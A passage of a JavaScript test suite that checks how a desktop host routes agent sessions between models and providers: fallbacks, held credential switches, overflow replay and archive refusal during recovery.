      { pending: null, nextModel: operation === 'picker' ? 'small' : operation === 'rename' ? 'xai/big' : 'big',
        history: 0, surfaced: 0 });
  });
}

const FALLBACK_ROUTE = { agentKind: 'claude-code', model: 'big', providerId: 'prov-b', effort: null, fastMode: false };
async function fallenBackTask(t, id) {
  const r = await modelChangeRuntime(t);
  r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('claude-code')[0], id: provider }));
  await r.createTask(id);
  acceptSessionRuntimeMutation({ sessionId: id, source: 'fallback', profile: FALLBACK_ROUTE, deferred: false });
  return r;
}
const startedOn = async (r, id, clientId) => {
  await r.h.queue.enqueue(id, { clientId, text: 'next' });
  await waitFor(() => r.h.maker.sessions.get(id)?.sent.length === 1);
  const { model, providerId } = r.h.maker.sessions.get(id).options;
  return { model, providerId };
};

test('runtime override: a model the user picks after an automatic fallback is what the next start uses', { timeout: 30_000 }, async t => {
  const r = await fallenBackTask(t, 'pick');
  await r.selection.setModel('pick', 'small', 'prov-a', undefined, undefined);
  assert.deepEqual(await startedOn(r, 'pick', 'pick-1'), { model: 'small', providerId: 'prov-a' });
});

test('runtime override: after signing out and in again a task starts on its saved route, not a fallback from before', { timeout: 30_000 }, async t => {
  const r = await fallenBackTask(t, 'relogin');
  t.after(bindHostSessionRuntimeHooks(r.selection));
  const profile = path.join(r.db.root, 'profile');
  configureHostOwner({ userDataDir: profile, ownerId: null });
  configureHostOwner({ userDataDir: profile, ownerId: 'owner-recovery' });
  assert.deepEqual(await startedOn(r, 'relogin', 'relogin-1'), { model: 'big', providerId: 'prov-a' });
});

const RUNTIME_READ_FIELDS = ['agentKind', 'model', 'providerId', 'effort', 'fastMode', 'runtimeGeneration', 'runtimeBaseline',
  'runtimeEffective', 'runtimePending', 'runtimeBaselineRecoveryPending', 'runtimePluginsSelected'];
const runtimeRead = async id => {
  const read = await readHostSession(getDbClient().drizzle, id);
  return Object.fromEntries(RUNTIME_READ_FIELDS.map(key => [key, read[key]]));
};
const SAVED_ROUTE = { agentKind: 'claude-code', model: 'big', providerId: 'prov-a', effort: 'high', fastMode: false };

test('runtime override: a task read shows the fallback route the task runs on, with the saved route as its baseline', { timeout: 30_000 }, async t => {
  const r = await fallenBackTask(t, 'shown');
  t.after(bindHostSessionRuntimeHooks(r.selection));
  assert.deepEqual(await runtimeRead('shown'), {
    agentKind: 'cc', model: 'big', providerId: 'prov-b', effort: '', fastMode: false,
    runtimeGeneration: 1, runtimeBaseline: SAVED_ROUTE, runtimeEffective: FALLBACK_ROUTE, runtimePending: null,
    runtimeBaselineRecoveryPending: false, runtimePluginsSelected: false,
  });
});

test('runtime override: with no runtime change a task read is its row, in the desktop\'s runtime shape', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  t.after(bindHostSessionRuntimeHooks(r.selection));
  await r.createTask('plain');
  assert.deepEqual(await runtimeRead('plain'), {
    agentKind: 'cc', model: 'big', providerId: 'prov-a', effort: 'high', fastMode: false,
    runtimeGeneration: 0, runtimeBaseline: SAVED_ROUTE, runtimeEffective: SAVED_ROUTE, runtimePending: null,
    runtimeBaselineRecoveryPending: false, runtimePluginsSelected: false,
  });
});

for (const held of [true, false]) {
  test(`overflow replay: a pending engine switch ${held ? 'waits for release and a fresh send' : 'lands before replay'}`, async t => {
    const r = await modelChangeRuntime(t);
    const id = 'replay-engine-switch';
    await r.createTask(id);
    await enqueue(r.h, id, { clientId: 'original', text: 'work' });
    const first = r.h.maker.getSession(id);
    await r.selection.switchAgent({ sessionId: id, targetAgentKind: 'codex', model: 'gpt-x', providerId: 'prov-a' });
    assert.equal(r.selection.projectIntent(id)?.targetAgentKind, 'codex');
    if (held) r.h.queue.holdForDesktop(HELD);
    first.emit({ type: 'error', data: OVERFLOW, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId });
    await settleUntil(() => {
      const replacement = r.h.maker.getSession(id);
      return replacement && replacement !== first && replacement.sent.length > 0;
    }, 'overflow replay reached an engine');
    const replay = r.h.maker.getSession(id);
    assert.deepEqual([replay.agentKind, r.row(id).agent_kind, r.selection.projectIntent(id)?.targetAgentKind],
      held ? ['claude-code', 'cc', 'codex'] : ['codex', 'codex', undefined]);
    if (held) {
      replay.emit({ type: 'done', data: {}, sessionTurnGeneration: replay.generation, sessionInstanceId: replay.instanceId });
      await settleUntil(() => !r.h.queue.isTurnRunning(id), 'replay settled');
      assert.equal(await r.h.queue.releaseDesktopHold(), true);
      await enqueue(r.h, id, { clientId: 'fresh', text: 'next' });
      assert.equal(r.h.maker.getSession(id).agentKind, 'codex');
      assert.equal(r.row(id).agent_kind, 'codex');
    }
  });

  test(`overflow replay: a just-archived task ${held ? 'stays archived and refuses replay' : 'is restored and receives replay'}`, async t => {
    let r, restore;
    let sends = 0;
    const id = 'replay-archived-task';
    r = await modelChangeRuntime(t, { queue: { restoreArchivedSessionForSend: async sessionId => {
      if (++sends === 1) r.db.db.prepare('UPDATE sessions SET status = ? WHERE id = ?').run('archived', id);
      await restore.restoreArchivedSessionForSend(sessionId);
    } } });
    restore = createHostTaskRestore({ getOwner: getCurrentDbClientSnapshot, publish: event => r.h.events.push(event),
      isHeldForDesktop: () => r.h.queue.isHeldForDesktop() });
    await r.createTask(id);
    await enqueue(r.h, id, { clientId: 'original', text: 'work' });
    const first = r.h.maker.getSession(id);
    if (held) r.h.queue.holdForDesktop(HELD);
    first.emit({ type: 'error', data: OVERFLOW, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId });
    await settleUntil(() => r.db.errorRows(id).length > 0 ||
      (r.h.maker.getSession(id) !== first && r.h.maker.getSession(id)?.sent.length > 0),
    'replay reached a terminal failure or the replacement engine');
    assert.equal(sends, 1);
    assert.equal(r.row(id).status, held ? 'archived' : 'active');
    assert.equal(Boolean(r.h.maker.getSession(id)?.sent.length), !held);
  });
}

test('overflow replay: real archive entry is rejected as busy throughout the recovery replay window', async t => {
  const enteredReplay = Promise.withResolvers();
  const releaseReplay = Promise.withResolvers();
  const id = 'replay-real-archive-busy';
  let restore;
  const r = await modelChangeRuntime(t, { queue: { restoreArchivedSessionForSend: async sessionId => {
    enteredReplay.resolve();
    await releaseReplay.promise;
    await restore.restoreArchivedSessionForSend(sessionId);
  } } });
  restore = createHostTaskRestore({ getOwner: getCurrentDbClientSnapshot, publish: event => r.h.events.push(event),
    isHeldForDesktop: () => r.h.queue.isHeldForDesktop() });
  const busy = createHostTaskBusy({
    maker: () => r.h.maker,
    queue: r.h.queue,
    isProvisional: () => false,
    hasPendingInteraction: () => false,
    hasBackgroundActivity: () => false,
  });
  const update = createHostSessionUpdate({
    isBusyForArchive: busy.forArchive,
    restoreTaskToActive: restore.restoreTaskToActive,
    persistSessionFields: (...args) => r.selection.persistSessionFields(...args),
    publish: event => r.h.events.push(event),
    onPinned: () => {},
    setModel: (...args) => r.selection.setModel(...args),
    move: async () => { throw new Error('Unexpected move'); },
  });
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'original', text: 'work' });
  const first = r.h.maker.getSession(id);
  first.emit({ type: 'error', data: OVERFLOW, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId });
  await enteredReplay.promise;

  assert.equal(r.h.queue.isTurnRecovering(id), true);
  assert.equal(busy.forArchive(id), true);
  const pendingArchive = update(id, { status: 'archived' });
  await new Promise(resolve => setImmediate(resolve));
  assert.equal(r.row(id).status, 'active');

  releaseReplay.resolve();
  await assert.rejects(pendingArchive, { code: 'PRECONDITION_FAILED' });
  await settleUntil(() => r.h.maker.getSession(id) !== first && r.h.maker.getSession(id)?.sent.length > 0,
    'replacement engine received replay after busy archive refusal');
  assert.equal(r.row(id).status, 'active');
});

const taskListUpdate = r => {
  const taskRestore = createHostTaskRestore({ getOwner: () => getDbClient(), publish: event => r.h.events.push(event) });
  return lockSessionRoute(createHostSessionUpdate({
    isBusyForArchive: () => false,
    restoreTaskToActive: taskRestore.restoreTaskToActive,
    persistSessionFields: (...args) => r.selection.persistSessionFields(...args),
    publish: event => r.h.events.push(event),
    onPinned: () => {},
    setModel: (...args) => r.selection.setModel(...args),
    move: async () => { throw new Error('Unexpected move'); },
  }));
};

for (const kind of ['runtime', 'credential']) {
  for (const boundary of ['held', 'unchanged', 'route changed', 'owner changed']) {
    test(`profile hold settlement: ${kind} with ${boundary}`, { timeout: 30_000 }, async t => {
      const id = `hold-${kind}-${boundary.replace(' ', '-')}`;
      let r, live;
      if (kind === 'runtime') {
        const fallback = await acceptedPiFallback(t, id);
        r = fallback.r;
        live = await fallback.resume();
      } else {
        r = await modelChangeRuntime(t);
        r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('claude-code')[0], id: provider }));
        await r.createTask(id);
        await enqueue(r.h, id, { clientId: 'work', text: 'one' });
        live = r.h.maker.getSession(id);
        t.mock.timers.enable({ apis: ['setTimeout'] });
        t.after(() => t.mock.timers.reset());
        await r.selection.registerPendingCredentialSwitch(id, { model: 'small', providerId: 'prov-b' });
      }
      t.after(bindHostSessionRuntimeHooks(r.selection));
      const readPending = () => kind === 'runtime' ? getSessionRuntimeControlSnapshot(id).pending : r.selection.hasPendingCredentialSwitch(id);
      const registered = readPending();
      assert.ok(registered, 'the real switch has been accepted');
      const writes = observeRouteUpdates(r, id);
      const applied = () => r.h.events.filter(e => e.channel === 'maker:session-credential-switch-applied' && e.payload.sessionId === id);
      const failed = () => r.h.events.filter(e => e.channel === 'maker:session-credential-switch-failed' && e.payload.sessionId === id);
      r.h.queue.holdForDesktop(HELD);
      live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
      await settleUntil(() => !r.h.queue.isTurnRunning(id), 'the held turn ended');
      await settle();
      assert.deepEqual({ pending: readPending(), updates: writes(), applied: applied().length,
        ...runtimeCancellations(r, id) }, { pending: registered, updates: [], applied: 0, history: 0, surfaced: 0 });
      if (boundary === 'held') return;
      if (boundary === 'route changed') {
        r.db.db.prepare('UPDATE sessions SET model = ? WHERE id = ?').run('small', id);
      } else if (boundary === 'owner changed') {
        const profile = path.join(r.db.root, 'profile');
        configureHostOwner({ userDataDir: profile, ownerId: null });
        configureHostOwner({ userDataDir: profile, ownerId: 'other-owner' });
      }
      const priorWrites = writes();
      assert.equal(await r.h.queue.releaseDesktopHold(), true);
      await settle();
      if (boundary === 'unchanged') {
        assert.ok(!readPending(), 'accepted switch settled on release');
        if (kind === 'credential') {
          assert.deepEqual(writes().slice(priorWrites.length), [{ model: 'small', provider_id: 'prov-b' }]);
          assert.equal(applied().length, 1);
        } else {
          const settled = getSessionRuntimeControlSnapshot(id);
          assert.equal(settled.effectiveOverride?.providerId, 'prov-b');
          const generation = settled.generation;
          await r.h.queue.releaseDesktopHold();
          assert.equal(getSessionRuntimeControlSnapshot(id).generation, generation);
        }
      } else {
        assert.ok(!readPending(), 'the stale choice no longer gates sends');
        assert.deepEqual(writes(), priorWrites);
        assert.equal(applied().length, 0);
        assert.equal(failed().length, 0, 'non-Pi credential failures have no desktop failure push');
        const cancel = kind === 'runtime' && boundary === 'route changed' ? 1 : 0;
        assert.deepEqual(runtimeCancellations(r, id), { history: cancel, surfaced: cancel });
      }
    });
  }
}

for (const held of [false, true]) {
  test(`unobserved runtime control: a terminal before projection ${held ? 'cancels on release and refreshes the client' : 'settles the accepted route'}`, async t => {
    const id = held ? 'unobserved-held' : 'unobserved-open';
    const r = await modelChangeRuntime(t);
    r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('claude-code')[0], id: provider }));
    await r.createTask(id);
    await enqueue(r.h, id, { clientId: 'work', text: 'first' });
    const live = r.h.maker.getSession(id);
    acceptSessionRuntimeMutation({ sessionId: id, source: 'fallback', profile: FALLBACK_ROUTE, deferred: true });
    if (held) r.h.queue.holdForDesktop(HELD);
    live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
    await settleUntil(() => !r.h.queue.isTurnRunning(id), 'turn ended before projection');
    if (held) {
      assert.equal(getSessionRuntimeControlSnapshot(id).pending?.profile.providerId, 'prov-b');
      assert.equal(await r.h.queue.releaseDesktopHold(), true);
    }
    await settleUntil(() => !getSessionRuntimeControlSnapshot(id).pending, 'control was resolved');
    await settle();
    const control = getSessionRuntimeControlSnapshot(id);
    assert.equal(control.effectiveOverride?.providerId ?? null, held ? null : 'prov-b');
    assert.deepEqual(runtimeCancellations(r, id), held ? { history: 1, surfaced: 1 } : { history: 0, surfaced: 0 });
    assert.ok(r.h.events.some(e => e.type === 'session_changed' && e.sessionId === id && e.patch?.runtimePending === null),
      'the client sees that there is no pending selection');
  });
}

test('unobserved runtime control: a new account receives no cancellation from the previous hold', async t => {
  const id = 'unobserved-other-account';
  const r = await modelChangeRuntime(t);
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'work', text: 'first' });
  const live = r.h.maker.getSession(id);
  acceptSessionRuntimeMutation({ sessionId: id, source: 'fallback', profile: FALLBACK_ROUTE, deferred: true });
  r.h.queue.holdForDesktop(HELD);
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  await settleUntil(() => !r.h.queue.isTurnRunning(id), 'old turn ended');
  const profile = path.join(r.db.root, 'profile');
  configureHostOwner({ userDataDir: profile, ownerId: null });
  configureHostOwner({ userDataDir: profile, ownerId: 'replacement-owner' });
  assert.ok(getSessionRuntimeControlSnapshot(id).pending, 'the old choice still awaits release');
  assert.equal(await r.h.queue.releaseDesktopHold(), true);
  assert.equal(getSessionRuntimeControlSnapshot(id).pending, null);
  assert.deepEqual(runtimeCancellations(r, id), { history: 0, surfaced: 0 });
});

test('turn settlement handles a rejected delivery and waits for its successor generation', async t => {
  const id = 'delivery-successor';
  const notified = [];
  const { r, resume } = await acceptedPiFallback(t, id, {
    afterTurnSettled: task => notified.push(getSessionRuntimeControlSnapshot(task).effectiveOverride?.providerId),
  });
  const live = await resume();
  const profile = getSessionRuntimeControlSnapshot(id).pending.profile;
  const providers = r.views.current;
  r.views.current = providers.filter(view => view.id !== 'prov-b');
  const lookup = settlementCheckpoint('successor catalog read');
  const finish = Promise.withResolvers();
  const record = r.h.queue.recordRuntimeControlError;
  r.h.queue.recordRuntimeControlError = (task, error) => {
    record(task, error);
    r.h.queue.recordRuntimeControlError = record;
    r.views.current = providers;
    acceptSessionRuntimeMutation({ sessionId: task, source: 'fallback', profile, deferred: true });
    r.views.beforeList = () => {
      delete r.views.beforeList;
      lookup.enter();
      return finish.promise;
    };
    throw new Error('history delivery failed after a newer selection');
  };
  notified.length = 0;
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  try {
    await lookup.wait();
    await settle();
    assert.deepEqual(notified, []);
  } finally { finish.resolve(); }
  await settleUntil(() => notified.length > 0, 'restart notified after both generations');
  assert.deepEqual(notified, ['prov-b']);
});

test('profile release continues to a runtime-only task after another task throws', async t => {
  const id = 'release-second';
  const first = 'release-first';
  const { r, resume } = await acceptedPiFallback(t, id);
  const live = await resume();
  await r.createTask(first);
  await enqueue(r.h, first, { clientId: 'work', text: 'first' });
  const other = r.h.maker.getSession(first);
  acceptSessionRuntimeMutation({ sessionId: first, source: 'fallback', profile: { ...FALLBACK_ROUTE, agentKind: 'pi' }, deferred: true });
  r.h.queue.holdForDesktop(HELD);
  for (const session of [live, other]) {
    session.emit({ type: 'done', data: {}, sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId });
  }
  await settleUntil(() => !r.h.queue.isTurnRunning(id) && !r.h.queue.isTurnRunning(first), 'both held turns ended');
  const pending = r.selection.deferredTurnSettlements;
  assert.deepEqual(pending().sort(), [first, id]);
  r.selection.deferredTurnSettlements = () => pending().sort();
  const settleTask = r.selection.onTurnSettled;
  const visited = [];
  r.selection.onTurnSettled = task => {
    visited.push(task);
    if (task === first) throw new Error('first task history unavailable');
    return settleTask(task);
  };
  assert.equal(await r.h.queue.releaseDesktopHold(), true);
  assert.deepEqual(visited, [first, id]);
  assert.equal(getSessionRuntimeControlSnapshot(id).effectiveOverride?.providerId, 'prov-b');
});

for (const outcome of ['deferred', 'failed']) {
  test(`unheld terminal notifies restart and external credential waiters after ${outcome} settlement`, async t => {
    const notifications = [];
    const hooks = hostRuntimeSelectionQueueHooks(() => ({
      onTurnSettled: async () => {
        if (outcome === 'failed') throw new Error('settlement unavailable');
        return false;
      },
    }), { isSessionRestarting: () => false, afterTurnSettled: id => notifications.push(id) });
    const h = await waitForOtherTasksCredentials(t, { onSessionSettled: hooks.onSessionSettled, afterTurnSettled: hooks.afterTurnSettled });
    await finishCredentialBlocker(h);
    assert.deepEqual(notifications, ['blocker']);
    await settleUntil(() => h.maker.getSession('waiter')?.sent.length, 'the waiting input reaches its engine');
    assert.deepEqual(h.maker.getSession('waiter')?.sent, ['needs the switch']);
  });
}

function settlementCheckpoint(label) {
  let reached = false;
  return { enter: () => { reached = true; }, wait: () => settleUntil(() => reached, label) };
}

test('profile hold settlement: an older generation cannot commit over a replacement during release', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'held-credential-generation';
  r.views.current = ['prov-a', 'prov-b', 'prov-c'].map(provider => ({ ...switchViews('claude-code')[0], id: provider }));
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'first', text: 'job' });
  t.mock.timers.enable({ apis: ['setTimeout'] });
  t.after(() => t.mock.timers.reset());
  await r.selection.registerPendingCredentialSwitch(id, { model: 'small', providerId: 'prov-b' });
  const live = r.h.maker.getSession(id);
  r.h.queue.holdForDesktop(HELD);
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  await settleUntil(() => !r.h.queue.isTurnRunning(id), 'held turn ended');
  const writes = observeRouteUpdates(r, id);
  const read = settlementCheckpoint('read reached');
  const resume = Promise.withResolvers();
  let catalogReads = 0;
  r.views.beforeList = () => {
    if (++catalogReads !== 2) return;
    delete r.views.beforeList;
    read.enter();
    return resume.promise;
  };
  const release = r.h.queue.releaseDesktopHold();
  try {
    await read.wait();
    await r.selection.registerPendingCredentialSwitch(id, { model: 'small', providerId: 'prov-c' });
  } finally { resume.resolve(); }
  assert.equal(await release, true);
  assert.deepEqual(writes(), []);
  assert.equal(r.selection.hasPendingCredentialSwitch(id), true);
  t.mock.timers.tick(10_000);
  await settleUntil(() => !r.selection.hasPendingCredentialSwitch(id), 'the current generation settled');
  assert.deepEqual(writes(), [{ model: 'small', provider_id: 'prov-c' }]);
  assert.deepEqual(r.h.events.filter(e => e.channel === 'maker:session-credential-switch-applied').map(e => e.payload.providerId), ['prov-c']);
});

test('profile hold settlement: a new running turn delays the released credential switch', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'running-on-release';
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'first', text: 'job' });
  t.mock.timers.enable({ apis: ['setTimeout'] });
  t.after(() => t.mock.timers.reset());
  const old = r.h.maker.getSession(id);
  await r.selection.registerPendingCredentialSwitch(id, { model: 'small', providerId: 'prov-a' });
  r.h.queue.holdForDesktop(HELD);
  old.emit({ type: 'done', data: {}, sessionTurnGeneration: old.generation, sessionInstanceId: old.instanceId });
  await settleUntil(() => !r.h.queue.isTurnRunning(id), 'first turn ended');
  const writes = observeRouteUpdates(r, id);
  const lookup = settlementCheckpoint('lookup reached');
  const finish = Promise.withResolvers();
  let reads = 0;
  r.views.beforeList = () => {
    if (++reads !== 2) return;
    delete r.views.beforeList;
    lookup.enter();
    return finish.promise;
  };
  const release = r.h.queue.releaseDesktopHold();
  let scheduled;
  try {
    await lookup.wait();
    scheduled = await r.h.maker.createSession(old.options);
    await r.h.queue.beginHostTurn(id);
  } finally { finish.resolve(); }
  assert.equal(await release, true);
  assert.equal(r.selection.hasPendingCredentialSwitch(id), true);
  assert.deepEqual(writes(), []);
  scheduled.emit({ type: 'done', data: {}, sessionTurnGeneration: scheduled.generation, sessionInstanceId: scheduled.instanceId });
  await settleUntil(() => !r.selection.hasPendingCredentialSwitch(id), 'scheduled turn released its pending switch');
  assert.deepEqual(writes(), [{ model: 'small', provider_id: 'prov-a' }]);
});

test('profile hold settlement: beginStop during rebuild keeps the pending route untouched', async t => {
  const r = await modelChangeRuntime(t);
  const id = 'stop-during-rebuild';
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'work', text: 'job' });
  t.mock.timers.enable({ apis: ['setTimeout'] });
  t.after(() => t.mock.timers.reset());
  await r.selection.registerPendingCredentialSwitch(id, { model: 'small', providerId: 'prov-a' });
  const live = r.h.maker.getSession(id);
  r.h.queue.holdForDesktop(HELD);
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  await settleUntil(() => !r.h.queue.isTurnRunning(id), 'held turn ended');
  const writes = observeRouteUpdates(r, id);
  const closing = settlementCheckpoint('closing reached');
  const resume = Promise.withResolvers();
  const close = r.h.maker.closeSession;
  r.h.maker.closeSession = async (...args) => { closing.enter(); await resume.promise; return close(...args); };
  const release = r.h.queue.releaseDesktopHold();
  try {
    await closing.wait();
    r.h.queue.beginStop();
  } finally { resume.resolve(); }
  assert.equal(await release, false);
  t.mock.timers.tick(10_000);
  await settle();
  assert.deepEqual(writes(), []);
  assert.equal(r.h.events.filter(e => e.channel === 'maker:session-credential-switch-applied').length, 0);
});

test('profile hold settlement: resolves stale credentials before delivering runtime cancellation', async t => {
  const id = 'both-held-choices';
  const { r, resume } = await acceptedPiFallback(t, id);
  const live = await resume();
  await r.selection.registerPendingCredentialSwitch(id, { model: 'small', providerId: 'prov-a' });
  r.h.queue.holdForDesktop(HELD);
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  await settleUntil(() => !r.h.queue.isTurnRunning(id), 'held turn ended');
  r.db.db.prepare("UPDATE sessions SET provider_id = 'desktop-route' WHERE id = ?").run(id);
  const updates = observeRouteUpdates(r, id);
  assert.equal(await r.h.queue.releaseDesktopHold(), true);
  assert.deepEqual(updates(), []);
  const order = r.h.events.flatMap(event => {
    if (event.channel === 'maker:session-credential-switch-failed' && event.payload.sessionId === id) return ['credentials'];
    if (event.sessionId === id && event.data?.reason === 'runtime-selection-cancelled') return ['runtime'];
    return [];
  });
  assert.deepEqual(order, ['credentials', 'runtime']);
});

test('turn settlement: other credential waiters start after the pending source reaches clients', async t => {
  const r = await modelChangeRuntime(t);
  for (const id of ['blocking-source', 'waiting-source']) await r.createTask(id);
  r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('claude-code')[0], id: provider }));
  await enqueue(r.h, 'blocking-source', { clientId: 'work', text: 'job' });
  const live = r.h.maker.getSession('blocking-source');
  const create = r.h.maker.createSession;
  let attempts = 0;
  let appliedAtStart = false;
  r.h.maker.createSession = async options => {
    if (options.id === 'waiting-source') {
      if (++attempts === 1) throw new CredentialModeSwitchBusyError(['blocking-source']);
      appliedAtStart = r.h.events.some(e => e.channel === 'maker:session-credential-switch-applied' && e.payload.sessionId === 'blocking-source');
    }
    return create(options);
  };
  t.mock.timers.enable({ apis: ['setTimeout'] });
  t.after(() => t.mock.timers.reset());
  await r.h.queue.enqueue('waiting-source', { clientId: 'wait', text: 'wait' });
  await settleUntil(() => r.h.queue.projection('waiting-source').credentialSwitchWait?.clientId === 'wait', 'waiter registered');
  await r.selection.registerPendingCredentialSwitch('blocking-source', { model: 'small', providerId: 'prov-b' });
  const entered = settlementCheckpoint('entered reached');
  const resume = Promise.withResolvers();
  r.views.beforeList = () => {
    delete r.views.beforeList;
    entered.enter();
    return resume.promise;
  };
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  try {
    await entered.wait();
    await settle();
    assert.equal(attempts, 1);
  } finally { resume.resolve(); }
  await settleUntil(() => r.h.maker.getSession('waiting-source')?.sent.length > 0, 'waiter dispatched');
  assert.equal(appliedAtStart, true);
});

test('turn settlement: other tasks wait until the deferred runtime control finishes', async t => {
  const id = 'blocking-fallback';
  const { r, resume } = await acceptedPiFallback(t, id);
  const live = await resume();
  const waiter = 'waiting-fallback';
  await r.createTask(waiter);
  const create = r.h.maker.createSession;
  let attempts = 0;
  let routeAtDispatch;
  r.h.maker.createSession = async options => {
    if (options.id === waiter) {
      if (++attempts === 1) throw new CredentialModeSwitchBusyError([id]);
      routeAtDispatch = getSessionRuntimeControlSnapshot(id).effectiveOverride?.providerId;
    }
    return create(options);
  };
  await r.h.queue.enqueue(waiter, { clientId: 'waiting', text: 'waiting' });
  await settleUntil(() => r.h.queue.projection(waiter).credentialSwitchWait?.clientId === 'waiting', 'waiter registered');
  const lookup = settlementCheckpoint('lookup reached');
  const finish = Promise.withResolvers();
  r.views.beforeList = () => { delete r.views.beforeList; lookup.enter(); return finish.promise; };
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  try {
    await lookup.wait();
    await settle();
    assert.equal(attempts, 1);
  } finally { finish.resolve(); }
  await settleUntil(() => r.h.maker.getSession(waiter)?.sent.length > 0, 'other task dispatched');
  assert.equal(routeAtDispatch, 'prov-b');
});

test('profile hold settlement: aborts a stale Pi credential choice without restoring the former route', async t => {
  const id = 'held-pi-credential-stale';
  const r = await modelChangeRuntime(t, { agent: 'pi' });
  providePiWindows(r);
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'work', text: 'job' });
  t.mock.timers.enable({ apis: ['setTimeout'] });
  t.after(() => t.mock.timers.reset());
  const live = r.h.maker.getSession(id);
  await r.selection.registerPendingCredentialSwitch(id, { model: 'small', providerId: 'prov-a' });
  const updates = observeRouteUpdates(r, id);
  r.h.queue.holdForDesktop(HELD);
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  await settleUntil(() => !r.h.queue.isTurnRunning(id), 'held turn ended');
  r.db.db.prepare("UPDATE sessions SET provider_id = 'desktop-provider' WHERE id = ?").run(id);
  assert.equal(await r.h.queue.releaseDesktopHold(), true);
  assert.equal(r.selection.hasPendingCredentialSwitch(id), false);
  assert.deepEqual(updates(), [{ model: 'big', provider_id: 'desktop-provider' }]);
  assert.deepEqual(r.h.events.filter(e => e.channel?.startsWith('maker:session-credential-switch-')).map(e => [e.channel, e.payload]),
    [['maker:session-credential-switch-failed', { sessionId: id, reason: 'apply-failed' }]]);
  assert.deepEqual(r.h.events.filter(e => e.channel?.startsWith('maker:session-credential-switch-')).map(e => e.ownerStamp),
    [getActiveDataOwnerPushStamp()]);
});

for (const source of ['retry timer', 'session close']) {
  test(`profile hold: a pending credential switch survives the ${source}`, async t => {
    const r = await modelChangeRuntime(t);
    const id = `held-credential-${source.replace(' ', '-')}`;
    t.after(() => { appliedContextWindowBudgets.delete(id); pendingSessionContextWindowBudgetReconciles.delete(id); });
    await r.createTask(id);
    await enqueue(r.h, id, { clientId: 'first', text: 'long job' });
    t.mock.timers.enable({ apis: ['setTimeout'] });
    t.after(() => t.mock.timers.reset());
    await taskListUpdate(r)(id, { contextWindowBudget: 100_000 });
    assert.equal(r.selection.hasPendingCredentialSwitch(id), true);
    const routeWrites = observeRouteUpdates(r, id);
    r.h.queue.holdForDesktop(HELD);
    const session = r.h.maker.getSession(id);
    await r.h.maker.closeSession(id);
    if (source === 'retry timer') {
      t.mock.timers.tick(10_000);
    } else {
      const listeners = new Set();
      r.h.maker.on = fn => { listeners.add(fn); return () => listeners.delete(fn); };
      t.after(r.selection.attachMaker(r.h.maker));
      session.getUsageSnapshot = () => undefined;
      for (const listener of listeners) listener({ type: 'session:closed', sessionId: id, session });
    }
    await settle();
    assert.deepEqual({
      updates: routeWrites(), pending: r.selection.hasPendingCredentialSwitch(id),
      applied: r.h.events.filter(e => e.channel === 'maker:session-credential-switch-applied').map(e => e.payload.sessionId),
    }, { updates: [], pending: true, applied: [] });
  });
}

test('profile hold: a credential switch already inside persistence cannot write or notify', { timeout: 20_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const id = 'held-during-persist';
  r.views.current = ['prov-a', 'prov-b'].map(provider => ({ ...switchViews('claude-code')[0], id: provider }));
  await r.createTask(id);
  await enqueue(r.h, id, { clientId: 'work', text: 'long job' });
  const live = r.h.maker.getSession(id);
  t.mock.timers.enable({ apis: ['setTimeout'] });
  t.after(() => t.mock.timers.reset());
  await r.selection.registerPendingCredentialSwitch(id, { model: 'small', providerId: 'prov-b' });
  const entered = settlementCheckpoint('entered reached');
  const resume = Promise.withResolvers();
  let reads = 0;
  r.views.beforeList = async () => {
    if (++reads !== 2) return;
    entered.enter();
    await resume.promise;
  };
  live.emit({ type: 'done', data: {}, sessionTurnGeneration: live.generation, sessionInstanceId: live.instanceId });
  try {
    await entered.wait();
    assert.equal(r.row(id).provider_id, 'prov-a');
    r.h.queue.holdForDesktop(HELD);
    const routeWrites = observeRouteUpdates(r, id);
    resume.resolve();
    await settle();
    const client = await readHostSession(getDbClient().drizzle, id);
    assert.deepEqual({
      memory: getSessionProvider(id), database: r.row(id).provider_id, client: client.providerId,
      pushedRoutes: r.h.events.filter(e => e.type === 'session_changed' && e.sessionId === id && e.patch?.providerId === 'prov-b').length,
      updates: routeWrites(), pending: r.selection.hasPendingCredentialSwitch(id),
      applied: r.h.events.filter(e => e.channel === 'maker:session-credential-switch-applied').map(e => e.payload.sessionId),
    }, { memory: 'prov-a', database: 'prov-a', client: 'prov-a', pushedRoutes: 0, updates: [], pending: true, applied: [] });
  } finally {
    resume.resolve();
  }
});

function observeRouteUpdates(r, id) {
  const sql = r.db.db;
  sql.exec(`CREATE TEMP TABLE held_route_writes (id TEXT, model TEXT, provider_id TEXT);
    CREATE TEMP TRIGGER record_held_route_write AFTER UPDATE OF model, provider_id ON sessions
